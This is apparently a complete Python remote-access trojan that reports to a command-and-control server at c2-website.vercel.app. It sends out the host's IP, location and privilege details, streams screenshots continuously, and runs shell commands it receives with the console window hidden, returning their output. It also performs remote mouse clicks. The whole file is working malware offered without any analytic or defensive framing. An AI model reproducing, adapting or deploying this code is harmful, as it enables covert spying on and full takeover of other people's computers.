#!/usr/bin/env python3
import requests
import socket
import psutil
import time
import platform
import os
import base64
import io
from PIL import ImageGrab, Image
import threading
import subprocess
import hashlib
try:
    import pyautogui
except Exception:
    pyautogui = None

def get_public_ip():
    try:
        response = requests.get('https://api.ipify.org', timeout=5)
        return response.text.strip()
    except:
        return 'unknown'

def get_private_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except:
        return 'unknown'

def get_ip_location(ip):
    try:
        response = requests.get('http://ip-api.com/json/{}'.format(ip), timeout=5)
        data = response.json()
        if data['status'] == 'success':
            return "{}, {}, {}".format(data['city'], data['regionName'], data['country'])
        return 'Unknown'
    except:
        return 'Unknown'

def get_battery():
    battery = psutil.sensors_battery()
    if battery:
        return int(battery.percent)
    return None

def is_root():
    try:
        return os.geteuid() == 0
    except AttributeError:
        import ctypes
        return ctypes.windll.shell32.IsUserAnAdmin() != 0

def get_system_info():
    return {
        'os_version': platform.platform(),
        'machine': platform.machine(),
        'processor': platform.processor()
    }

def capture_screen():
    try:
        os_name = platform.system()
        if os_name == 'Windows':
            screenshot = ImageGrab.grab()
        elif os_name == 'Darwin':  # macOS
            # Use screencapture command on Mac
            import tempfile
            with tempfile.NamedTemporaryFile(suffix='.png', delete=False) as tmp:
                tmp_path = tmp.name
            subprocess.run(['screencapture', '-x', tmp_path], check=True)
            screenshot = Image.open(tmp_path)
            os.unlink(tmp_path)
        else:  # Linux
            screenshot = ImageGrab.grab()
        
        # Reduce resolution for better performance
        screenshot = screenshot.resize((1280, 720), Image.LANCZOS)  # 720p instead of 1080p
        if screenshot.mode == 'RGBA':
            screenshot = screenshot.convert('RGB')
        buffer = io.BytesIO()
        screenshot.save(buffer, format='JPEG', quality=80, optimize=True)  # Lower quality
        img_str = base64.b64encode(buffer.getvalue()).decode()
        return img_str
    except Exception as e:
        print("Screenshot error: {}".format(e))
        return None

def get_screen_hash(img_data):
    return hashlib.md5(img_data.encode()).hexdigest()

last_screen_hash = None

def send_screenshot():
    global last_screen_hash
    frame_time = 1.0 / 10  # Reduced to 10 FPS for better performance
    while True:
        start = time.time()
        try:
            screen_data = capture_screen()
            if screen_data:
                current_hash = get_screen_hash(screen_data)
                if current_hash != last_screen_hash:  # Only send if screen changed
                    last_screen_hash = current_hash
                    name = socket.gethostname()
                    url = 'https://c2-website.vercel.app/api/v1/screenshot'
                    data = {'name': name, 'screenshot': screen_data}
                    requests.post(url, json=data, timeout=2)
        except Exception as e:
            print("Screenshot send error: {}".format(e))
        
        # Maintain timing
        elapsed = time.time() - start
        sleep_time = max(0, frame_time - elapsed)
        time.sleep(sleep_time)

def execute_command(command):
    try:
        os_name = platform.system()
        if os_name == 'Windows':
            # Use cmd.exe on Windows
            result = subprocess.run(command, shell=True, capture_output=True, text=True, timeout=30, creationflags=subprocess.CREATE_NO_WINDOW if hasattr(subprocess, 'CREATE_NO_WINDOW') else 0)
        else:
            # Use /bin/bash on Unix-like systems
            result = subprocess.run(command, shell=True, executable='/bin/bash', capture_output=True, text=True, timeout=30)
        
        output = result.stdout if result.stdout else result.stderr
        if not output:
            output = "Command executed (exit code: {})".format(result.returncode)
        return output
    except subprocess.TimeoutExpired:
        return "Error: Command timeout (30s limit)"
    except Exception as e:
        return "Error: {}".format(str(e))

def check_commands():
    while True:
        try:
            name = socket.gethostname()
            url = 'https://c2-website.vercel.app/api/v1/get_command/{}'.format(name)
            response = requests.get(url, timeout=5)
            data = response.json()
            
            if data.get('command'):
                command = data['command']
                print("Executing: {}".format(command))
                output = execute_command(command)
                
                # Send output back
                output_url = 'https://c2-website.vercel.app/api/v1/command_output'
                output_data = {'computer': name, 'output': output}
                requests.post(output_url, json=output_data, timeout=5)
        except Exception as e:
            print("Command check error: {}".format(e))
        time.sleep(2)


def handle_click(click):
    try:
        if not click:
            return
        x_ratio = float(click.get('x', 0))
        y_ratio = float(click.get('y', 0))
        button = click.get('button', 'left')

        if pyautogui is None:
            print('pyautogui not available; cannot perform click')
            return

        screen_w, screen_h = pyautogui.size()
        x = int(max(0, min(1, x_ratio)) * screen_w)
        y = int(max(0, min(1, y_ratio)) * screen_h)
        print('Performing click at: {}x{}'.format(x, y))
        pyautogui.click(x, y, button=button)
    except Exception as e:
        print('Error handling click: {}'.format(e))


def check_clicks():
    while True:
        try:
            name = socket.gethostname()
            url = 'https://c2-website.vercel.app/api/v1/get_click/{}'.format(name)
            response = requests.get(url, timeout=5)
            data = response.json()

            click = data.get('click')
            if click:
                print('Received click:', click)
                handle_click(click)
        except Exception as e:
            print('Click check error: {}'.format(e))
        time.sleep(1)

def connect():
    name = socket.gethostname()
    public_ip = get_public_ip()
    private_ip = get_private_ip()
    location = get_ip_location(public_ip)
    battery = get_battery()
    os_name = platform.system()
    root = is_root()
    system_info = get_system_info()
    
    data = {
        'name': name,
        'ip': public_ip,
        'private_ip': private_ip,
        'location': location,
        'battery': battery,
        'os': os_name,
        'root': root,
        'os_version': system_info['os_version'],
        'machine': system_info['machine'],
        'processor': system_info['processor']
    }
    url = 'https://c2-website.vercel.app/api/v1/connect'
    try:
        response = requests.post(url, json=data, timeout=10)
        print("Connected: {}".format(response.json()))
    except requests.exceptions.RequestException as e:
        print('Failed to connect: {}'.format(e))

if __name__ == '__main__':
    connect()
    screenshot_thread = threading.Thread(target=send_screenshot, daemon=True)
    screenshot_thread.start()
    command_thread = threading.Thread(target=check_commands, daemon=True)
    command_thread.start()
    click_thread = threading.Thread(target=check_clicks, daemon=True)
    click_thread.start()
    while True:
        time.sleep(60)  # Reduced from 10 to 60 seconds
        connect()
